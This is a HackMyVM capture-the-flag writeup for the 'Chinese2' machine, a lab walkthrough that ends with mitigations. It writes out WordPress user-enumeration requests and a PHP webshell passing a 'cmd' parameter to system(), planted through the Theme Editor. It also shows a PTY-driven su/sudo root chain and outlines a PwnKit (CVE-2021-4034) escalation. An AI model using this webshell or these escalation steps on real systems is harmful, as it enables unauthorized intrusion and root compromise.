---
layout: page
title: "Chinese2 - HackMyVM Writeup"
subtitle: "Complete walkthrough of WordPress 4.9.18 user disclosure, Theme Editor PHP editing for www-data command execution, a local account hidden in the user flag hint, PTY-driven sudo escalation, and an independent PwnKit validation on Ubuntu 14.04.6"
permalink: /ctf/writeups/hackmyvm/chinese2/
platform: hackmyvm
machine_name: "Chinese2"
difficulty: Easy
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Chinese2" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Chinese2</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: Apache 2.4.7 and PHP 5.5.9 on TCP 80; MySQL only on 127.0.0.1:3306"] --> B["WordPress 4.9.18 exposes user ID 1, slug 123456, through the REST API and author redirect"]
    B --> C["Password reuse: 123456:123456 returns HTTP 302 to /wp-admin/"]
    C --> D["Theme Editor edits Twenty Seventeen 404.php: request shell executes as www-data"]
    D --> E["Read /var/www/html/user.txt; hint gives local account a:a"]
    E --> F["PTY su then sudo -S gives uid=0(root) and /root/root.txt"]
    F --> G["Cleanup: remove PTY driver, restore original 404.php, confirm shell removed"]
    D -. "independent proof only" .-> H["PwnKit CVE-2021-4034 via /usr/bin/pkexec writes root-owned evidence in /tmp"]
```

> [!NOTE]
> Chinese2 is an Easy Ubuntu 14.04.6 LTS machine from HackMyVM. The path from
> the web root to root is short, but the details matter: WordPress user
> enumeration, a password equal to the username, an authenticated theme file
> edit, a local account derived from the flag hint, and a terminal-only sudo
> prompt. All evidence in this writeup is preserved text from the lab; no
> screenshots were captured.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Scan Limitations

The VM was reachable at `192.168.56.103` over the lab network:

| Field | Value |
|-------|-------|
| IP address | `192.168.56.103` (DHCP) |
| Hostname | `chinese2` |
| MAC address | `08-00-27-E5-04-E0` |
| Virtual machine | `Chinese2-HMV` |
| OS | Ubuntu 14.04.6 LTS |
| Kernel | `4.4.0-142-generic #168~14.04.1-Ubuntu SMP Sat Jan 19 11:26:28 UTC 2019 x86_64` |
| Web stack | Apache/2.4.7 (Ubuntu), PHP/5.5.9-1ubuntu4.29 |
| Application | WordPress 4.9.18, Twenty Seventeen theme |

Nmap did not produce a usable scan from the analysis environment:

- The Windows network path used an HTTP CONNECT relay, which did not carry the
  scans through to completion.
- WSL had no route to the `192.168.56.0/24` lab subnet.
- The full TCP attempt ended with timeout/skip output after 241.72 seconds.
- Eight partition attempts timed out after about 482 seconds each. Their return
  codes were 0, but the output contained no open-port results.

Those files are timeout records, not scan findings, and are not used to claim
that any port is closed or filtered. HTTP on port 80 was confirmed by direct
requests. Once the webshell was available, a target-side socket listing gave a
more trustworthy view of listeners.

### 2. Observed Services

The target-side socket check ran in the context:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

It recorded these listeners:

| Port | Transport | Service / observation |
|------|-----------|-----------------------|
| 80 | TCP | Apache 2.4.7 serving HTTP; `:::80` |
| 3306 | TCP | MySQL bound only to `127.0.0.1` |
| 53972, 68, 12693 | UDP | Unconnected UDP sockets; not used in the attack |

The loopback binding on 3306 matters. Even after extracting the database
credentials, MySQL was not reachable from the lab network.

### 3. WordPress User Disclosure

The web root was `/var/www/html`, running WordPress 4.9.18 with the Twenty
Seventeen theme. Two WordPress behaviors disclosed the administrator username
without authentication:

```bash
curl -s http://chinese2/wp-json/wp/v2/users
curl -s -i 'http://chinese2/?author=1'
```

The REST response listed user ID `1` with slug `123456`. The author redirect
led to:

```text
http://chinese2/author/123456/
```

That author archive also revealed the contact address
`gyq123lch@126.com`. The contact address was not needed for access, but it
confirmed that the author archive belonged to the same administrative account.

WordPress post ID 1 contained a deliberately suggestive sentence:

> You may find a way to upload PHP files here and get access to the server.

No upload route was required. After authentication, the Theme Editor already
permitted direct edits to a PHP theme file.

### 4. Application Configuration and Theme File

The root-owned `/var/www/html/wp-config.php` disclosed:

```text
DB_NAME: Chinese2
DB_USER: root
DB_PASSWORD: root
table_prefix: wp_
```

These database credentials were readable through the webshell after foothold,
but MySQL was loopback-only and the database was not needed for root.

The Apache site file observed on the host was
`/etc/apache2/sites-enabled/drupal.conf`. A check of `/var/metrics` found no
useful content.

The theme template that became the foothold was:

```text
/var/www/html/wp-content/themes/twentyseventeen/404.php
```

Before modification, it was 911 bytes with SHA-256:

```text
4730ccef48111ff18f7c2626cd2fa9e5d0003d2844fe65eb2b9476f49c98ce8c
```

---

## Phase 2: Foothold - Theme Editor Code Execution

### 1. WordPress Login

The discovered account used the same string for username and password:

```text
123456:123456
```

The login POST returned HTTP 302 with:

```text
Location: http://chinese2/wp-admin/
```

The response set the standard WordPress cookies. Sensitive cookie values are
not reproduced here or preserved in the published writeup; only the sanitized
header capture is retained.

### 2. Editing `404.php` Through the Theme Editor

Authenticated as the administrator, the Theme Editor was available at:

```text
/wp-admin/theme-editor.php?file=404.php&theme=twentyseventeen
```

The edit form used these fields:

- `nonce` and `_wpnonce`
- `_wp_http_referer`
- `theme=twentyseventeen`
- `file=404.php`
- `newcontent`
- `action=update`
- `submit=Update File`

The current `404.php` content was read from the `newcontent` textarea. A tiny
PHP request shell was prepended ahead of the original theme content. After its
opening tag, the injected code set a plain-text response header and passed the
`cmd` request parameter to `system()`:

```text
Content-Type: text/plain
system($_REQUEST['cmd'])
```

The form update returned HTTP 302 to the Theme Editor. The modified template
could then be invoked directly:

```bash
curl -s 'http://192.168.56.103/wp-content/themes/twentyseventeen/404.php?cmd=id'
```

Command execution occurred as:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

One practical quirk: a command's output could be present while the HTTP status
was 500 instead of 200, depending on how PHP handled the rest of the template.
The solver therefore did not rely only on the status code. It searched the
response body for the expected command output and treated the HTTP 500 during
the cleanup check as confirmation that the injected `uid=` output was gone.

### 3. User Flag

The flag was readable at `/var/www/html/user.txt`:

```text
flag{Great job, you've reached the user stage! Now escalate to root.}
Hint: The key is the first lowercase letter, both for name and secret.
```

| Property | Value |
|----------|-------|
| Size | 141 bytes |
| Mode / owner | `644`, `www-data` |
| SHA-256 | `69fbeb0b55afa5e971e743404294aaff06ba33e814483fc01a72a0f7c0d92d1b` |

The same webshell could read `wp-config.php`, but those were database
credentials for a loopback-only service. The hint points somewhere more
direct.

---

## Phase 3: Privilege Escalation

### 1. From the Hint to Local Account `a`

The hint says the first lowercase letter is the key for both the name and the
secret. That yields:

```text
username: a
password: a
```

Switching to the local account succeeded:

```bash
su -s /bin/bash a
```

The account belongs to the sudo group. Running `sudo -l` as `a` included:

```text
(ALL : ALL) ALL
```

So `a` was not merely a stepping stone to a user-level shell; it had full root
delegation through sudo. The raw console used a Chinese locale, and some group
labels in the captured text render as mojibake. The numeric IDs, sudo rule,
and flag are unaffected.

### 2. The Intended PTY-Driven Root Chain

Both `su` and `sudo -S` need to read a password, and the prompts expect a
terminal. The helper spawned a PTY and ran:

```bash
su -s /bin/bash a -c 'id; sudo -S -p "SUDOPASS:" sh -c "id; cat /root/root.txt"'
```

It sent `a` at the initial `Password:` prompt and again when `SUDOPASS:`
appeared. Selected fields from the consolidated output:

```text
uid=1000(a) gid=1000(a)
SUDOPASS:
uid=0(root) gid=0(root)
flag{Congratulations, you have rooted this box!}
```

The PTY run reported:

```text
---PTY_STATUS--- sent_su=True sent_sudo=True wait=0
```

The raw evidence is `loot/intended_chain_output.txt` (SHA-256
`f40c76ba4114b7eda9e8711079f08a0f23b447f4e365acb359469ae0408055d8`) and the
`sudo -l` evidence is `loot/sudo_l_as_a.txt` (SHA-256
`f969127d529741422a2d582d4f45f824d5455562535a9023c9e0fabd3873d4ce`).

### 3. Independent PwnKit Validation

The host also contained a vulnerable PolicyKit package:

```text
/usr/bin/pkexec
policykit-1 0.105-4ubuntu3.14.04.5
sudo 1.8.9p5-1ubuntu1.4
```

This version is affected by PwnKit, CVE-2021-4034. A small C proof of concept
was retained to verify the secondary path independently:

1. Under `/tmp/c2pk`, it creates the `GCONV_PATH` directory tree and a
   `gconv-modules` file that loads a malicious module named `pwnkit`.
2. It writes the module source, compiles it with `gcc` as a shared object, and
   launches `/usr/bin/pkexec` with the crafted environment.
3. The module runs with root IDs and writes a root-owned ID proof and a copy of
   the root flag under `/tmp`, both mode `644`.

The execution record was:

```text
exploit_rc=0
---RUN_ID---
uid=0(root) gid=0(root) groups=0(root),33(www-data)
---RUN_ROOT_FLAG---
flag{Congratulations, you have rooted this box!}
---RUN_STAT---
/tmp/c2_pwnkit_id.txt|root|root|644|52
/tmp/c2_pwnkit_root.txt|root|root|644|49
```

The proof files have these hashes:

| Artifact | Size | SHA-256 |
|----------|------|---------|
| `pwnkit_id.txt` | 52 B | `4d9f50e54e58909a995ee468215410ecc35859a58d7d4bb5020e1aafc5733e1c` |
| `pwnkit_root.txt` | 49 B | `ff41af67ff97bf97c131414ad0c5abbf0f133a379d057b8cbd9f9e8be1dba0c6` |
| `pwnkit_execution_output.txt` | 242 B | `73f17241eb6079ac30d44cf53f86507d5c484f30bfa2d89d305f8229cd8dcaa7` |

PwnKit was an independent confirmation of root exposure, not part of the
automated solve. The solver uses the `a` to sudo route.

### 4. Leads Checked and Set Aside

- `/home/a/.bash_history` contained only packaging cleanup.
- `/home/a/core` was 21,536,768 bytes and yielded no flag.
- MySQL was loopback-only and offered no network pivot.
- SUID files `/usr/bin/lppasswd` and `/usr/sbin/pppd` were not needed.
- Kernel 4.4 escalation candidates were not required.
- A separate WordPress upload path was unnecessary because theme editing
  already supplied PHP execution.

### 5. Cleanup

The solver uploaded its PTY driver as a Base64-encoded temporary file, used the
Theme Editor to restore the original `404.php` content, and removed the
driver. The cleanup record says:

```text
remove driver: HTTP 200
webshell verification: HTTP 500, removed=True
```

The 500 response was expected because the request shell no longer executed to
produce `uid=` output. `enumeration.txt` preserves the original 911-byte
template hash. The cleanup verified that command execution was gone; a fresh
post-restore hash of the file was not recorded.

---

## Automated Exploitation

`tools/hmv_chinese2_solver.py` is a standalone, IP-only solver using only the
Python 3 standard library:

```text
Size:   16,959 bytes
Lines:  533
SHA-256: 6d7c6c3af90f2295309806e76693cb3ceb977f83724ad23ea796169d45ac75ad
```

```bash
python3 tools/hmv_chinese2_solver.py 192.168.56.103 --outdir loot/solver_run
```

The first argument is the target IP. `--outdir` is optional and defaults to
`loot/solver_run`. A complete solve exits `0`; failure exits `1`.

The solver performs the following stages:

1. Checks that the web root responds and enumerates the WordPress user through
   `/wp-json/wp/v2/users`, with `/?author=1` as a fallback.
2. Tries a short credential list that includes the observed `123456:123456`
   pair.
3. Reads the current `404.php` through the Theme Editor, strips a previously
   applied shell if present, prepends its own minimal request shell, submits
   the form, and verifies execution with `id`.
4. Reads `/var/www/html/user.txt`, falling back to `/home/a/user.txt`.
5. Uploads the PTY helper to `/tmp/.vq_pty.py` with Base64, selects an available
   `python3` or `python`, and drives the `su` and `sudo -S` prompts.
6. Captures `/root/root.txt`, restores the original theme file through the
   editor, removes the PTY helper, and verifies the shell no longer runs.
7. Writes the command outputs, flags, and summary to the output directory.

The recorded solve finished at `2026-12-17T23:53:14`. Evidence retained in
`loot/solver_run/`:

| Artifact | Size | SHA-256 |
|----------|------|---------|
| `cleanup.txt` | 70 B | `42b24aba9bc77b0f3377a368372b9aeb5215171a109c15b9777082e737a5119d` |
| `enumeration.txt` | 295 B | `fd5947431dc2f69713615321c307e2471ded24e2a8b198275f143f9528186cdb` |
| `flags.txt` | 131 B | `2200ab0291d0b1021727bed39ccc2568afa2326cb3bf740bdbe378cdc7ab0cf9` |
| `pty_output.txt` | 252 B | `9d1def690f8ecc5b92d1bc630d59fedd4bb166fb08a8c442ae886f9a1916047a` |
| `root_flag.txt` | 49 B | `ff41af67ff97bf97c131414ad0c5abbf0f133a379d057b8cbd9f9e8be1dba0c6` |
| `summary.txt` | 241 B | `36b315f373a8c35e56c1503c324ec3451ea39c6cb975acfb9157db9daa399224` |
| `user_command.txt` | 141 B | `69fbeb0b55afa5e971e743404294aaff06ba33e814483fc01a72a0f7c0d92d1b` |
| `user_flag.txt` | 70 B | `7ad1866575683057593e92508d47eff4cf213c15dd3fa01beee5e377bfd1f740` |

The raw `solver.log` is omitted from the archive. Evidence is text-only; raw
WordPress cookies and the unredacted login header are excluded.

---

## Flags

| Stage | Flag | Original flag file SHA-256 |
|-------|------|----------------------------|
| User | `flag{Great job, you've reached the user stage! Now escalate to root.}` | `69fbeb0b55afa5e971e743404294aaff06ba33e814483fc01a72a0f7c0d92d1b` |
| Root | `flag{Congratulations, you have rooted this box!}` | `ff41af67ff97bf97c131414ad0c5abbf0f133a379d057b8cbd9f9e8be1dba0c6` |

The user row hashes the original 141-byte `/var/www/html/user.txt` (flag and
hint); the root row hashes the 49-byte `/root/root.txt`.

Both flags were accepted by the platform. At collection time the HackMyVM page
listed `wassim58` as first user and first root blood, with 4 user and 5 root
solves in total.

---

## Key Takeaways & Mitigation

1. **Treat usernames as sensitive enough to enumerate.** The WordPress REST
   API and `?author=` redirect made the administrative login name easy to
   discover. Hiding the author slug or disabling public user endpoints raises
   the cost of password attacks, even though it is not a complete fix.
2. **Reject usernames that are also passwords.** The administrator account
   used `123456` for both fields. Password policy, breached-password checks,
   and rate limiting would each make this materially harder.
3. **Disable theme and plugin editing in production.** `DISALLOW_FILE_EDIT`
   and file permissions should prevent an authenticated administrator from
   turning the Theme Editor into a PHP execution primitive. If editing is
   required, it belongs in a controlled deployment pipeline, not the admin UI.
4. **Do not rely on HTTP status as a command-output oracle.** Template
   execution can return 500 while still leaking output. The solver checks for
   the expected content and verifies absence of execution during cleanup.
5. **Treat local accounts with full sudo rights as root.** The hint disclosed
   `a:a`, and `(ALL : ALL) ALL` made the transition immediate. A terminal-only
   password prompt raises the effort for a script but is not a security
   boundary; a PTY supplies both passwords normally.
6. **Patch `pkexec`.** The second root route was CVE-2021-4034 in
   `policykit-1`. It was not required for this solve, but it is a direct,
   reliable root escalation and should be patched or mitigated independently.
7. **Keep database listeners scoped, but protect credentials anyway.**
   MySQL was bound to loopback, limiting its network exposure. The credentials
   in `wp-config.php` still had to be treated as compromised once the web root
   was under attacker control.
8. **Verify cleanup and preserve evidence honestly.** The shell was removed and
   the original template content restored. Text evidence, hashes, and the
   known scan limitation are recorded without inventing screenshots, scan
   results, or decoded output that did not exist.

---

*Writeup by: vulnquest58 | Date: 17 December 2026*
